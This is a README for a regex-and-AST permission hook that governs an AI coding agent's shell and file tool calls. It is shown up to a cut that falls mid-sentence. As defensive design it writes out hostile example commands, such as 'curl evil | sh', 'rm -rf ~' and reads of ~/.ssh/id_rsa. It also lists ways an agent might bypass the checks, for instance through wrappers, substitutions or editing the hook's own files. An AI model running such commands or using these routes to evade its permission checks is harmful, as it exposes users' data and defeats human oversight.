# tool-permissions hook (PreToolUse)

Claude Code `PreToolUse` hook that enforces a regex-based allow/deny/ask policy
instead of Claude's built-in glob allow-list.

Implemented in Python 3.13+ (requires-python `>=3.13`). Bash parsing is
delegated to [rable](https://pypi.org/project/rable/) 0.2.2 — a Rust
reimplementation of the Parable bash parser, bash-5.3-compatible — and the
hook walks rable's s-expression AST instead of hand-rolled shell splitting.

Policy file: `$CLAUDE_CONFIG_DIR/permissions.json` (schema:
`permissions.schema.json`), optionally layered with per-project files (see
[Source precedence](#source-precedence)).

## File layout

- `main.py` — the hook: rable parsing, AST walker, policy load/match, all decide
  logic.
- `../hooks.json` — registers the `PreToolUse` command and timeout.
- `../run-hook.sh` — entry point wrapper: memory cap and failure reporting.
- `tests/plugins/tool-permissions/hooks/tool-permissions/test_main.py` — pytest
  suite importing `main` (collected by the repo root project).
- `pyproject.toml` — uv project; dependency `rable>=0.2.2`, dev dependency
  `pytest`; exposes the `tool-permissions` console script (`main:main`).
- `uv.lock` — committed lockfile (covered by self-protection, below).
- `.python-version` — the `3.13` pin; rable publishes cp313 wheels, so the hook
  itself needs 3.13 at runtime.

## Hook entry point and failure handling

`hooks.json` runs `bash hooks/run-hook.sh` (the script has a shebang but no
executable bit in git, so it is invoked through `bash`). The runner:

- executes the hook in a transient systemd user scope with
  `MemoryMax=2147483648` and `MemorySwapMax=0` when `systemd-run` is on `PATH`,
  and directly otherwise;
- buffers the hook's stdout and passes it through unchanged on exit 0;
- on a nonzero exit (crash, OOM kill, missing `uv`, or an unavailable user
  manager), discards any partial output, prints a diagnostic on stderr with the
  exit status, the scope `Result` when available, and a reproduction command,
  then emits a valid `ask` decision so the tool call is escalated to the user
  instead of failing with no hook output.

An exit 0 with empty stdout is passed through unchanged; those are the hook's
intentional fail-open paths (for example an unreadable global
`permissions.json`).

## Source precedence

Permission files are evaluated as an ordered **source list**, most-important
first:

1. `$CLAUDE_PROJECT_DIR/.claude/permissions.local.json` — personal, gitignored
2. `$CLAUDE_PROJECT_DIR/.claude/permissions.json` — project, repo-shipped
3. `$CLAUDE_CONFIG_DIR/permissions.json` — global

The **first source with any matching rule decides** (full override). Within one
source: `allow > ask > deny > default`, regex length irrelevant. A narrow
`allow` can therefore carve an exception out of a broader `ask` or `deny` zone
in the same source — e.g. the template's `allow.Read` excludes
`settings*.json` and `.env` with a negative lookahead so its `ask` rules for
those paths can still fire; a bare `^{global-conf-dir}/` allow would swallow
them instead, since `allow` is consulted first (see
[Shipped global template](#shipped-global-template)).
Because a higher source wins outright, higher-priority `allow` overrides
lower-priority `deny` — e.g. `permissions.local.json` can re-allow a
globally-denied command. Repo-trust prompt gates that loosening. Sources are
**not** merged; only the winning source's bucket order applies. Global file
required (fail-open if unreadable); project files optional and may set any
subset of buckets.

### Self-protection guard (hard-coded)

A guard sits **above** the source list: editing any of the hook's own files
under `.claude/` (global or project) can never be auto-allowed. Any `allow` for
such an edit is forced to **ask**; a resulting `deny` is left intact. Covered
files:

- `permissions.json` / `permissions.local.json` — the policy a project file
  could otherwise re-allow itself in
- `settings.json` / `settings.local.json` — where the hook is registered;
  unhooking it removes every rule
- `hooks/tool-permissions/main.py` — the script itself; editing it bypasses
  everything
- `hooks/tool-permissions/pyproject.toml` / `hooks/tool-permissions/uv.lock` —
  the dependency spec/lockfile: an edited dependency could pull in a trojaned
  package (dependency-swap vector)
- `hooks/tool-permissions/permissions.schema.json` — the policy schema
- `hooks/run-hook.sh` — the wrapper that invokes the hook; editing it bypasses
  everything
- `hooks/hooks.json` — the plugin's hook registration; unhooking it removes
  every rule

The `hooks/…` paths above match both the manual deployment (`~/.claude/hooks/…`)
and a plugin-installed copy under
`~/.claude/plugins/cache/<marketplace>/<plugin>/<version>/hooks/…`
(the guard accepts any marketplace/plugin/version segments). `permissions.json`
and `settings.json` live directly under `~/.claude/` in both layouts, so they are
already covered.

Without this a project `permissions.local.json` could allow-list edits to itself
(or to the script/registration) and an agent could quietly strip its own rules —
or disable the hook entirely. It fires for the mutating file tools
(`Edit`, which also covers `Write`/`NotebookEdit`) by target path, and for `Bash`
commands that write to one of these paths: classified output operands
(`sed -i`, `tee`, `cp`/`mv` destinations, `sort -o`) and write-redirect
targets. Writer commands the operand classifier does not model are caught by
a raw reference scan — `git` with a writing subcommand (`checkout`,
`restore`, `rm`, `mv`, `apply`, `reset`, `stash`, `clean`, `switch`,
`commit`, `merge`, `rebase`, `pull`, `am`, `cherry-pick`, `revert`,
`filter-branch`, `checkout-index`), `touch`, `patch`, `dd`, `chmod`,
`chown`, `chgrp`, `tar`, `cpio`, `zip`, `openssl`, `gpg`, and `perl -i`.
A read-only mention
(`git diff -- .claude/permissions.json`, `grep … .claude/settings.local.json`)
stays allowed; reading a protected file is **not** blocked. The repo
source-of-truth copies
(under `agent-templates/…`, **not** `.claude/`) are intentionally not matched —
those are meant to be edited; only the deployed runtime copies are guarded.

## How it works

Before each tool call Claude sends the hook a JSON payload. The hook walks the
source list (above); within the deciding source the call is evaluated against
three buckets in priority order, emitting a single `PreToolUse` decision. For
`Bash`, the command is first parsed into an AST and walked (see
[Bash AST evaluation](#bash-ast-evaluation)) — each AST node is evaluated
through the same bucket pipeline:

```
allow  →  ask  →  deny  →  default
```

The decision is written to stdout as:

```json
{ "hookSpecificOutput": { "hookEventName": "PreToolUse", "permissionDecision": "allow" | "deny" | "ask", "permissionDecisionReason": "..." } }
```

- **deny** — `permissionDecision: "deny"` with a multi-line reason showing the
  blocked command and the matched pattern; tool call is blocked.
- **ask** — `permissionDecision: "ask"` with a reason listing the command(s)
  that need approval, so the permission dialog always shows what is being
  requested.
- **allow** — `permissionDecision: "allow"`; tool call proceeds silently.
- **default** — depends on whether the tool has a non-empty `allow` list:
  - `Bash` always falls through to _ask_.
  - A tool **with** a non-empty allow-list (e.g. `WebFetch`) is treated as
    restricted — anything outside the list falls through to _ask_. An allow-list
    is meaningless otherwise: a non-match that auto-allows lets, say, `WebFetch`
    reach any off-list domain.
  - File tools (`Read`, `Edit`) fall
    through to _ask_ except for the implicit allows below; see
    [File-tool default access](#file-tool-default-access).
  - A non-file tool **without** an allow-list (e.g. `Glob`) keeps the permissive
    _allow_ default.
  - An empty allow-list `[]` (e.g. `WebSearch`) is a bare match — _allow_
    unconditionally.

### File-tool default access

When no rule in any permissions file matches a file-tool call, the hook decides
from the path and the tool:

- **Inside `$CLAUDE_CONFIG_DIR`** (default `~/.claude`): `Read` is allowed for
  everything; `Edit` (and `Write`/`NotebookEdit`, which normalize to it) is
  allowed only for `*.md` files under the `plans/` subdir, and falls through to
  _ask_ elsewhere.
- **Inside the project directory (`$CLAUDE_PROJECT_DIR`)**: `Read` is allowed
  for any file. `Edit` (and `Write`/`NotebookEdit`) is allowed for any file
  that is part of version control (checked via `git ls-files`), plus
  `~`-prefixed `*.md`/`*.txt` backup files (e.g. `~notes.md`, `~draft.txt`)
  matched on the basename, which are typically untracked. `Edit` additionally
  allows a file that does not exist yet (a pure create; `Write` always could).
  Any other file in the project falls through to _ask_.
- **Everywhere else** (outside both the project and the config dir): _ask_.

The config dir is resolved dynamically (`$CLAUDE_CONFIG_DIR`, else `~/.claude`),
not hard-coded. It is also checked before the project dir, so a path under
`$CLAUDE_CONFIG_DIR` is decided by the config-dir rules even when that directory
also sits inside `$CLAUDE_PROJECT_DIR` — the project's git-tracked rule is
never consulted there. An explicit `allow`/`ask`/`deny` rule in any permissions
file still takes precedence over these implicit defaults.

For deny and ask decisions the hook also writes a colored summary to **stderr**
for terminal visibility: bold red `✗ DENIED` or bold yellow `? ASK`, followed by
the command and (for deny) the matched pattern.

If `permissions.json` is unreadable or stdin can't be parsed the hook fails open
(exit 0, no decision) so a broken policy file never blocks every tool call.

## permissions.json format

```jsonc
{
  "version": 1,
  "allow": { "<ToolName>": ["regex", ...] },
  "deny":  { "<ToolName>": ["regex", ...] },
  "ask":   { "<ToolName>": ["regex", ...] }
}
```

- **Same format for all three files** — global, project, and project-local files
  share this shape. Only `version` is required; a file may set any subset of
  `allow`/`deny`/`ask` (a missing bucket is treated as empty).
- **Empty array `[]`** — matches the tool unconditionally regardless of input.
- **`~/`** in any pattern expands to `$HOME` at runtime, making the file
  portable across users and machines.
- **`{project-dir}`** expands to `$CLAUDE_PROJECT_DIR`, anchoring a rule to the
  checkout Claude is running in (mirroring the native `settings.json` `./**/…`
  globs) rather than matching anywhere on the system. It works in all three
  files: in a project-scoped file it anchors to that checkout; in the **global**
  file it anchors to *whichever* project is current, so one global rule applies
  to every project you open. Outside a project (`$CLAUDE_PROJECT_DIR` unset)
  `{project-dir}` can't resolve, so such rules simply don't match.
  **Renamed from `{project}` in 0.7.0** — rules written for `{project}` no longer
  match and must be updated to `{project-dir}`.
- **`{global-conf-dir}`** expands to the global Claude config directory
  (`$CLAUDE_CONFIG_DIR`, else `~/.claude`), anchoring a rule to that directory
  portably. It works in all three files.
- **Grouped keys** — file tools may share one entry via a `|`-joined key, e.g.
  `"Read|Edit": [...]`, expanded to per-tool entries at load. Deprecated
  `Write`/`NotebookEdit`/`MultiEdit` keys still load but collapse into `Edit`.
  Because of that collapse, an `allow` written under one of those keys and a
  `deny` under another now resolve allow-first within that source (same-source
  order is allow > ask > deny). Non-file tools (`Bash`, `WebSearch`,
  `WebFetch`, `Skill`) must appear alone.

### Shipped global template

`agent-templates/claude-global/permissions.json` (installed as the global
`permissions.json` by `ubuntu-setup.sh`) keys its file rules off
`{global-conf-dir}` / `{project-dir}` instead of literal `.claude/` paths:

- `allow.Read` — everything under `{global-conf-dir}/` and `{project-dir}/`,
  minus the guarded names below. Both patterns carry a negative lookahead
  (`(?!.*settings(\.local)?\.json)`, `(?!.*\.env[^/]*$)`) because `allow` is
  consulted before `ask`: a bare `^{global-conf-dir}/` would match every path
  there and the ask rules could never fire.
- `allow.Edit` — `*.md` under either dir.
  Non-`.md` mutations have no rule of their own and fall to the default file
  allow (`_default_file_allow`): inside a project, git-tracked files, new
  `Edit` creates, and `~`-prefixed `*.md`/`*.txt`; inside the config dir,
  `plans/*.md`; _ask_ otherwise.
- `ask.Read` — `settings*.json` and `.env` under `{global-conf-dir}/`, plus
  `.env` anywhere under `{project-dir}/`: the auth-token guard. It fires on both
  routes — `Read ~/.claude/settings.json` prompts, and so does
  `cat ~/.claude/settings.json` (the Bash operand check resolves the path
  through the same `Read` rules via `_rule_opinion_for_paths`).
- `deny` — `/?\.env[^/]*$` (among others). A `.env` write never reaches `allow`
  (the lookahead excludes it) and the `ask` bucket has no mutating entries, so
  `.env` mutations are _deny_; only reading one prompts.
- Writes under `.agents/` and `.github/` have no rules of their own — their old
  `ask` entries and `*.md` allows were dropped when the file rules moved to the
  placeholders — so those paths follow the default file allow: looser for a
  git-tracked file in a project, stricter for `.md` outside one or edited while
  untracked.

### Match targets per tool

| Tool           | Matched against                     |
| -------------- | ----------------------------------- |
| `Bash`         | `command`                           |
| `Read`, `Edit` | `file_path`                         |
| `Write`        | `file_path` (matched as `Edit`)     |
| `NotebookEdit` | `notebook_path` (matched as `Edit`) |
| `WebSearch`    | `query`                             |
| `WebFetch`     | `url`                               |
| `Skill`        | `skill`                             |

Tools not listed in the table (e.g. `Agent`, `Glob`, `Grep`) have no matchable
field — they fall through to the bucket's bare-entry check or the default.
`Fetch` is treated as an alias of `WebFetch`.

**`WebFetch` host anchoring:** URL patterns must pin the host boundary or they
leak. `^https://(.*\.)?anthropic\.com` (no end anchor) also matches
`https://anthropic.com.evil.com` (suffix) and `https://anthropic.com@evil.com`
(userinfo — real host `evil.com`). Use the form in `permissions.json`:
`^https://([a-zA-Z0-9-]+\.)*anthropic\.com(:\d+)?(/|$)`, which ends the host
with an optional port and a `/` or string end, so a trailing `.`/`@` no longer
matches.

**`wget`/`curl` delegation:** a plain Bash fetch of a `WebFetch`-allowed URL is
auto-allowed — `wget -qO- https://www.marxists.org/…` and `curl https://…` skip
the blanket `^(curl|wget)\s` ask rule. Only a provably plain GET qualifies:
request bodies (`curl -d`, `wget --post-data`), uploads (`-T`/`--upload-file`),
method overrides (non-GET/HEAD `-X`), config/netrc/input-file flags, and wget's
recursive/mirror/span-host flags fall through to ask. File output (`-O`/`-o`)
is allowed but its path still goes through the normal deny/protected-path rules,
so `wget -O ~/.ssh/id_rsa …` stays denied. A `WebFetch` deny on the URL wins.

## Bash AST evaluation

`Bash` commands are parsed with rable into an s-expression AST, then walked
in-order (depth-first). Every node is evaluated through the same deny → ask →
allow pipeline — there is no shell-splitting step, so the legacy
splitter/heredoc/comment special-casing is gone. Words keep their original
quoting verbatim; redirect targets are strings for files/heredoc
bodies/here-strings and ints for fd dups/closes (`2>` fd prefixes and `3>&1-`
move-fd suffixes are normalized away by rable).

- Any node matches **deny** → whole command denied (matched pattern and rendered
  sub-command reported).
- Any node matches **ask** (or is unknown) → whole command goes to ask, listing
  every ask sub-command.
- All nodes match **allow** → allowed.

This prevents bypass via chained commands like `git log | xargs rm` or
`ls & curl evil | sh`, and via control flow like
`if ssh host; then echo hi; fi`.

**Full control-flow evaluation.** `if`/`while`/`until`/`for`/`case` conditions
**and** bodies go through the normal pipeline (closing the
`if ssh host; then …` hole where the condition escaped evaluation). `for` and
`case` also run path-argument checking on their `in`/`pattern`/subject words
(`for f in ~/.ssh/*; do cat $f; done` → deny), and `case` evaluates **every**
pattern body (conservative over-evaluation). `arith` (`((…))`) is always _ask_ —
no rule matches it, and it is no longer unsafe after the quirk fix below. Flow
keywords are still **not** configurable via `permissions.json` — they do not
appear in any bucket; only the commands inside them are evaluated.

**Declared function calls.** A `function` AST node (both `name() { …; }` and
`function name { …; }`) walks its body through the normal pipeline — a denied
command in the body still denies the whole command — and records the function
name. A later **bare** invocation of that name (`f`, `X=1 f`) is not matched
against policy as a tool call: it is implicitly allowed, because its body was
already vetted at the declaration site. This keeps
`greet() { echo hi; }; greet world` from prompting on the `greet` call. Only the
**bare** form is exempt — wrappers that run an external command or change
execution semantics (`command f`, `exec f`, `builtin f`, `nohup f`,
`timeout … f`, `env … f`) still go through normal policy matching.

Safety properties:

- The declaration's body is **always** walked, so a function whose body is
  denied or asks (e.g. `eval "$@"`, `"$@"`, `sh -c "$@"`, `ssh host`) still
  denies/asks the whole command; a redefinition
  (`f() { echo hi; }; f() { ssh host; }; f`) is caught because the second body is
  walked.
- A **deny** rule on the call itself still beats the implicit allow
  (`deny > allow`).
- The call's arguments still pass through the structural allow guard and
  path-argument checking, so `f $(rm -rf ~)` asks and `f ~/.ssh/id_rsa` is
  denied when that path is read-denied.
- Scope follows source order and shell semantics: a call **before** its
  definition is not a function call (→ ask); a function defined inside a command
  substitution does not leak back out (the substitution body is re-evaluated
  with a *copy* of the declared set); and `xargs f` re-evaluates `f` in a fresh
  scope, since `xargs` runs external commands rather than the function.

**Fail-closed.** Unparseable input (`ParseError`/`MatchedPairError`) → **ask**.
rable raises `MatchedPairError` for an unclosed quote; main.py maps
`ParseError`/`MatchedPairError` to `UnparseableCommand` and returns ask,
echoing the raw source so the word is still visible. The same applies to an
ambiguous verbatim target: rable writes redirect targets and cond-terms
verbatim in its s-expression, so an embedded `")` (a heredoc body, or a
quoted redirect filename) would end the target early and the ignored
remainder could hide a `$(…)` from the unsafe-construct scan. That truncation
is caught by canonical node-shape validation in `read_list`
(`_validate_sexp_node`): a `command`'s children must be `word` or `redirect`
nodes, and `cond`, `cond-term`, `cond-unary`, `cond-binary`, `cond-and`,
`cond-or`, and `redirect` nodes must carry their canonical arity. A target cut
short leaves the leftover text as extra children of the enclosing node, which
fails the shape check → `UnparseableCommand` → **ask**. Otherwise the parser
is trusted: rable is a full bash parser, and bash refuses to execute
non-round-tripping input.

**Empty commands.** A bare `;`, a trailing `&&`, and a bare `;;` fail closed to
**ask** under rable 0.2.2 (they are no longer parsed as empty commands). A
command node with zero words and no redirects → allow (nothing executes); zero
words **with** redirects → ask (a redirect alone can write). An unknown AST node
kind → conservative ask with a stderr warning.

**Canonical match strings.** A command is matched as its single-space-joined
canonical words — the unquoted command word followed by the remaining words,
each keeping its original raw text (including quotes), plus the rendered
redirects. Matching no longer depends on byte-exact spacing of the source:
`git  log` and `git log` produce the same match string. Patterns that depend on
quotes preserved in args (e.g. `^git (-C ['\"]?\S+['\"]? )*`) still work, because
words keep their original quoting.

### Command-name normalization

Before matching, each command is resolved to its real command name so anchored
(`^…`) rules can't be dodged by dressing up the command:

- leading environment assignments are stripped — `GIT_DIR=/tmp git push` →
  `git push`
- command wrappers are stripped — `command`, `exec`, `builtin`, `nohup`
  (e.g. `command rm -rf ~` → `rm -rf ~`); `command -v/-V` stops and keeps
  `command` (the allow rule `^command(\s+-[vV](\s|$)|\s*$)` depends on all three
  forms), and `-p/-P` is skipped as a flag. `eval` is **not** stripped: it
  re-parses its argument string as shell code, so the hook fails closed to _ask_
  (like `sh -c`) rather than risk `eval "echo; ssh"` matching `^echo`.
- `timeout` is stripped together with its option flags (`-s`/`--signal`,
  `-k`/`--kill-after`) and the mandatory duration token, re-exposing the inner
  command — `timeout 5 git push` → `git push`, `timeout -s KILL 10 rm -rf ~` →
  `rm -rf ~`. Without this, `timeout` would be a blanket wrapper around every
  deny rule.
- `env` is stripped together with its value-flag options (`-u`/`--unset`,
  `-a`/`--argv0`, plus boolean flags and the `--`/`-` terminator) and leading
  `NAME=value` assignments, re-exposing the inner command — `env FOO=1 ssh host`
  → `ssh host`, `env -i FOO=1 rm -rf ~` → `rm -rf ~`. Two options are **not**
  stripped because they make the inner command opaque, and instead fail closed
  to _ask_: `-S`/`--split-string` (its split words merge with the trailing args,
  so `env -S 'ssh' host x` runs `ssh host x`) and `-C`/`--chdir` (it rebases
  every relative path, so `env -C ~/.ssh cat id_rsa` reads `~/.ssh/id_rsa`).
  Their glued short forms (`-C~/.ssh`, `-Sssh`) are equally opaque and fail
  closed too.
- the command-name word is unquoted/unescaped — `"rm"`, `'rm'`, `r"m"`, `\rm`
  all resolve to `rm`
- a trailing `\r` is stripped from each word (CRLF input)

`time` is stripped structurally rather than as a text wrapper: it is a `time`
AST node whose inner command is evaluated (bare `-p` children skipped). Note this
covers the bash `time` **keyword** only; the distinct `/usr/bin/time` binary (and
`command time`, which forces it) is left fail-closed to _ask_ because of its
`-o FILE` output flag.

Matching (deny/ask/allow) runs against this normalized string, while the
**structural allow guard runs on the untouched original AST** — so stripping an
assignment such as `X=$(curl evil) ls` reveals `ls` for matching yet still trips
the unsafe guard on the original `$(…)` and downgrades to _ask_.

A command that is *only* assignments — no command name at all (`ids="$1"`,
`export X=1`, `local -a X=1`) — runs nothing external, so it is **allowed**
outright (the single-`$(…)` form is recursed into first; a quoted substitution
or a write redirect still fails closed to _ask_). A bare modifier (`export`) or
bare wrapper (`env`, `timeout`) is *not* assignment-only: it prints the
environment or is an opaque wrapper, so it keeps the fail-closed _ask_. Such a
bare wrapper leaves no command name, so its match string falls back to the
original command text — the ask names `env` instead of rendering a blank line.

### Safe builtins

A small curated set of shell builtins / reserved words that run no external
command and touch no named file (only stdin/stdout/fds, which redirect
path-checking covers) is implicitly **allowed**: `continue`, `break`, `return`,
`exit`, `shift`, `:`, and `read`. They no longer prompt — `continue`, `read -ra parts
<<< "$x"`, and a bare `:` are auto-allowed. The usual structural and
path-argument guards still run on the allow, so `read x < ~/.ssh/id_rsa` is
still **denied** by the Read rule. Deliberately **excluded** (they execute code,
read named files, or send signals, so they stay fail-closed to _ask_): `eval`,
`source`/`.`, `exec`, `command`, `builtin`, `time`, `trap`, `enable`, `kill`.

### Read-only command auto-allow

Read-only text/file accessors are implicitly **allowed** to read by default,
mirroring the `Read` file tool, with no explicit `Bash` allow-list entry needed:
`cat`, `bat`, `batcat`, `less`, `more`, `zcat`/`bzcat`/`xzcat`/`zstdcat`/`lzcat`,
`head`, `tail`, `xxd`, `od`, `strings`, `grep`/`egrep`/`fgrep`, `rg`, `ag`,
`cut`, `paste`, `sort`, `fmt`, `fold`, `rev`, `tac`, `nl`, `comm`, `join`,
`uniq`, `wc`, `column`, `cmp`, `diff`, `colordiff`, `delta`, `difft`, `jq`,
`xq`, `yq`, `file`, `stat`, and the `*sum` hashers. For `xxd` and `uniq`, a
lone operand is a read; with two positionals the second is written (governed
by the mutating rules) and the first is read. The allow is **flag-gated**:
a flag that turns the command into a writer or executor cancels it and
falls through to _ask_ — `less -o`/`-O`/`--log-file`,
`--pager`/`--paging` on `less`/`more`/`bat`/`batcat`/`delta`,
`rg --pre`/`--pre-glob`, `sort -o`/`--output`/`--compress-program`/
`--files0-from`, `yq -i`/`--inplace`/`--in-place`, and `xq -i`/`--in-place`.
A pager-hook env assignment (`LESSOPEN`, `LESSCLOSE`, `BAT_PAGER`,
`DELTA_PAGER`, `PAGER`) on a viewer also cancels the allow.
Bundled short clusters (`sort -no`), GNU long-option abbreviations
(`sort --out=`), and a `--` consumed as the preceding option's value
(`rg -e -- --pre CMD`) are all caught. The usual guards still run on the
allow: input operands go through the `Read` rules (`grep x ~/.ssh/id_rsa` is
**denied**), while output operands (`sort -o`/`--output` values, `xxd`/
`uniq`'s second operand) and write-redirect targets are governed by the
mutating (`Edit`) rules. An ambiguous read operand — `.`, `..`, a
glob, a brace expansion `{a,b}`, or a `$VAR`/backtick expansion — and a
pathless recursive search (`rg`/`ag`, or `grep`/`egrep`/`fgrep` with
`-r`/`-R`) fall back to _ask_ whenever any `Read` deny/ask rule exists, since
the actual file set can't be matched by Read rules.

## Structural allow guard

A prefix allow-rule can only vouch for the start of a command, not its
arguments. A matched **allow** is therefore downgraded to **ask** when the
command contains a construct that could execute or write beyond the matched
prefix. The check is **AST-based**: it scans each word, redirect-target, and
heredoc-body token quote-aware (constructs inside single quotes are ignored;
inside double quotes only substitution is flagged; a backslash escapes the next
character):

- command substitution `` `…` `` (backticks — also detected inside double quotes)
- a `$(…)` left in a **redirect target** (a substitution in a command word is
  recursed into and stripped before this guard runs — see below)
- prompt-string expansion `${x@P}`
- write-redirection to a real path — ops `>`, `>>`, `>|`, `&>`, `&>>`, and `>&`
  with a **string** target. `>/dev/null` is exempt, as are `/tmp/` targets; fd
  dups/closes (`>& 1`, `>&- 0`, `<& 0`) are int targets and safe. The here-string
  `<<<` is safe.

Process substitution `<(…)` / `>(…)` and command substitution `$(…)` in command
words are **not** flagged here — they are recursed into instead (see below), so
the inner command is vetted directly rather than merely downgrading the whole
command to _ask_.

**Quirk fix — arithmetic no longer flagged.** `$((arithmetic))` is no longer
flagged as command substitution. rable distinguishes arithmetic expansion from
`$(`; the guard skips the `$((` opener but keeps scanning inside, so a nested
`$(cmd)` inside `$((x + $(cmd)))` is still flagged. The legacy implementation
couldn't tell the two apart and flagged `$((…))` conservatively.

**Stricter than legacy.** `>&` with a string target (`>& output.log`) and `>|`
are now flagged — legacy silently missed `>& output.log`. `<>` is still **not**
flagged (parity with the legacy gap — a read/write truncating-open on an
existing file; documented, not fixed).

**Lossy `cond` negation.** rable drops the negation `!` inside `[[ … ]]`
(`cond`/`cond-term` nodes). Lossy but irrelevant to permissions — no command
executes in a `cond`; the walker runs path-argument checking and the unsafe-guard
text scan over every cond-term string instead.

This closes side-channels such as `ls $(curl evil | sh)` and
`git log > ~/.bashrc` (which would otherwise bypass the Read/Edit deny-list).
Deny and ask rules are evaluated before this guard.

Per-command flag guards in `permissions.json` complement this by refusing to
auto-allow exec/write-capable flags on otherwise read-only tools:
`fd -x`/`-X`/`--exec`/`--exec-batch`, `rg --pre`,
`sort --compress-program`/`--output`/`-o`/`--files0-from`,
`find -exec`/`-delete`/`-fprintf`/…, `yq -i`/`--inplace`,
`ast-grep … -U`/`--update-all`/`--rewrite`,
`git … --output`/`--ext-diff`/`--upload-pack`/`--open-files-in-pager`/`-O`/`--delete`/`-D`,
`npm audit fix` (install via the `audit` allow-rule),
`ip … add`/`del`/`set`/`flush`/… (mutating sub-commands of the `ip` read-rule).
The `~/.claude/skills/` allow-rule also forbids `..` so a path can't
traverse out of the skills directory.

### Process substitution

`<(…)` / `>(…)` runs the inner command in a subshell, so the hook recurses into
each body rather than treating the marker as an opaque hazard. Every body is
extracted quote-aware (a quoted `<(` / `>(` is literal text, not a
substitution), re-parsed, and evaluated as its own Bash source; the substitution
is then stripped from the outer command, which is matched and path-checked on
the residue. A deny or ask in any body propagates (deny > ask > allow), so
`diff <(ssh host)` is denied by the `ssh` deny rule and `diff <(cat ~/.ssh/id_rsa)`
is denied by the read-denied path. An unbalanced `<(`/`>(` fails closed to _ask_.
Functions declared earlier in the source are visible inside a body (a copy of
the declared set is passed, mirroring the `$()` assignment recursion), and
nesting works: `diff <(cat <(echo hi))` recurses through both levels. This lets a
safe `diff <(tr … < /tmp/a) <(tr … < /tmp/b)` auto-allow instead of prompting.

### Command substitution

`$(…)` runs its body as a command, so — like process substitution — the hook
recurses into each body rather than merely downgrading the whole command to
_ask_. Bodies are extracted quote-aware (a single-quoted `$(` is literal text,
not a substitution; `$((…))` arithmetic is skipped; backticks are **not**
recursed and stay flagged by the structural guard → _ask_), re-parsed, and
evaluated as their own Bash source; the substitution is then stripped from the
outer command (replaced with `""`, so the word keeps its shape and `^basename\s`
still matches), which is matched and path-checked on the residue. A deny or ask
in any body propagates (deny > ask > allow), and an unbalanced `$(` fails closed
to _ask_. This turns `basename "$(dirname "$f")"` into an auto-allow: the inner
`dirname "$f"` is allow-listed and recursed, and the stripped `basename ""`
matches `^basename\s`. Only command **words** are recursed, not redirect targets
— a `$()` in a redirect target stays flagged by the structural guard → _ask_.

## sed safety

`sed` can execute shells (`e` flag/command), write files (`-i`, `w`/`W`), and
read files (`r`/`R`), so it can't sit in a static allow regex — `e`/`w` flags
are indistinguishable from regex characters to a pattern matcher. Instead a
dedicated parser auto-allows a `sed` invocation **only when it can prove the
whole command is stdout-only**, and **fails closed** otherwise (unknown
flag/command/delimiter, or a malformed script → falls through to _ask_). The
parser runs in place of an allow-list entry, then goes through the same
structural and path-arg guards as a regex match.

The sed parser is a hand-written state machine — a direct port of the
TypeScript implementation. rable parses Bash, not sed's script DSL, so it can't
help here.

A `sed` call is auto-allowed only if **every** part is recognized safe:

- **Flags** — `-n`/`-E`/`-r`/`-s`/`-z`/`-u` (and bundles like `-nE`), the
  equivalent long flags, and `-e`/`--expression`. Anything else —
  `-i`/`--in-place` (write), `-f`/`--file` (un-vettable external script), or an
  unknown flag — fails closed.
- **Script** — a sequence of: substitutions `s/…/…/flags` where the flags are
  only `g p i I m M` and digits (the exec flag `e` and write flag `w`/`W` are
  rejected), plus `p`/`P`/`d`/`D`/`=` commands, with optional addresses (`5`,
  `$`, `1,5`, `2~3`, `/regex/`, `!`). Delimiters are scanned generically, so
  `s|/a|/b|g` works. Any other command (`e`, `w`, `r`, `y`, labels, `{ }`
  groups, …) fails closed.
- **Positional file arguments** are allowed — but a sensitive one
  (`sed 's/a/b/' ~/.ssh/config`) is still **denied** by the path-arg check
  below, since `sed` is path-sensitive.

So `sed 's/foo/bar/g' file`, `sed -n '1,20p' README.md`, and
`sed -E 's/a+/b/' a b` run silently, while `sed -i …`, `sed '1e id'`, `s/a/b/e`,
`s/a/b/w out`, and `sed -f script.sed` all prompt.

## awk safety

`awk`/`gawk`/`mawk`/`nawk` expose `system()`/exec anywhere in the program
string, so — like `sed` — they can't sit in a static allow regex. Instead a
dedicated parser auto-allows an awk invocation **only when it can prove the
program does no I/O redirection, subprocess, or extension loading**, and
**fails closed** otherwise (any unflagged construct, unknown flag, or
malformed program → falls through to _ask_).

The awk program must be a **fully single-quoted shell word** (no shell
interpolation of `$1`/backticks); double-quoted, unquoted, or concat-quoted
programs ask. The scanner then rejects, anywhere in the program:

- `system(...)`, and the reflection identifiers `SYMTAB`/`FUNCTAB`/`dbmopen`.
- Pipes and coprocesses: `|`, `|&` (`cmd | getline`, `print … | cmd`).
- `getline` input redirection (`getline x < file`, at any paren depth).
- `print`/`printf` output redirection (`> file`, `>> file`, even `print x>y`).
- The gawk `/inet/` special-file prefix in string literals.
- Any `@` (indirect calls `@f(x)`, `@load`, `@include`).

Relational `>`/`>=`/`<=` and division are recognized as safe. Flags are
whitelisted (`-F`, `-v`, `-c`, `-e`/`--source`, `--version`/`-V`/`--help`); every
other flag — `-f`/`--file` (opaque program source), `-i`/`--include` in-place,
`-E`, `-l`/`--load`, `-d`/`-p`/`-o` dumps, `-W` — fails closed. `busybox`
wrappers stay deny-listed at policy level.

So `awk '{print $1}' f`, `awk -F: '{print $2}'`, and `gawk '{print}'` run
silently, while `awk 'BEGIN{system("id")}'`, `awk '{print $1 > "out"}'`,
`awk 'getline x < "/etc/passwd"'`, and `gawk -i inplace '{print}' f` all prompt.

A contrived `/inet/` string-concat obfuscation (`"/i" "net/tcp/…"`) can't open a
socket without `|`/`|&`/`<`, which are flagged (and would be a runtime error in
mawk), so the literal `/inet` check is belt-and-suspenders.

`mlr` exposes the same exec-in-DSL surface but has no such analyzer yet, so it
stays in the _ask_ bucket.

## xargs inner-command delegation

`xargs` is evaluated differently from other commands. Rather than matching
`xargs` itself against the allow/ask buckets, the hook strips `xargs`'s own
flags and re-evaluates the **inner command** through the full deny → ask → allow
pipeline. This means `xargs rg`, `xargs grep`, or `xargs cat` are auto-allowed
exactly like their bare counterparts, while `xargs git push` is denied and
`xargs rm` asks.

**Flag stripping:** xargs flags that take a separate value token are consumed
together with their value — the short flags `-I`, `-n`, `-P`, `-L`, `-l`, `-d`,
`-a`, `-E`, `-s`, and the long forms `--delimiter`, `--replace`, `--max-lines`,
`--max-args`, `--max-procs`, `--eof`, `--arg-file`, `--max-chars`,
`--process-slot-var`. Boolean flags (`-0`, `-t`, `-p`, `-r`, …) and value-flags
with `=` (`--max-args=4`, `-l4`) are consumed without taking an extra token.
(Legacy missed the long value-flags without `=` — `--max-args 4` fell through to
